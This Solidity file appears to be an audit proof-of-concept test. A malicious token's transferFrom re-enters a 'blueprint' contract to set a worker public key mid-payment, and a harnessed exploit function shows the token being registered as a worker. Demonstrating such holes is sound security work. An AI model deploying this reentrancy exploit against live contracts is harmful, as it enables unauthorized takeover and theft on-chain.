// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousToken_467_L05_r1 {
    address public blueprint;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    bool public reentered;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (!reentered) {
            reentered = true;
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature("setWorkerPublicKey(bytes)", hex"deadbeef")
            );
            require(ok, "reentrant setWorkerPublicKey failed");
        }
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        return true;
    }
}

contract Exploit_467_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        MaliciousToken_467_L05_r1 token = new MaliciousToken_467_L05_r1(address(blueprint));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 100e18);
        vm.prank(victim);
        token.approve(address(blueprint), 100e18);

        bytes32 pid = keccak256("reentrancy-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            address(token)
        );

        address[] memory workers = blueprint.getWorkerAddresses();
        bool found = false;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == address(token)) {
                found = true;
                break;
            }
        }
        assertTrue(found, "malicious token not registered as worker");
        assertEq(blueprint.getWorkerPublicKey(address(token)), hex"deadbeef");
    }
}
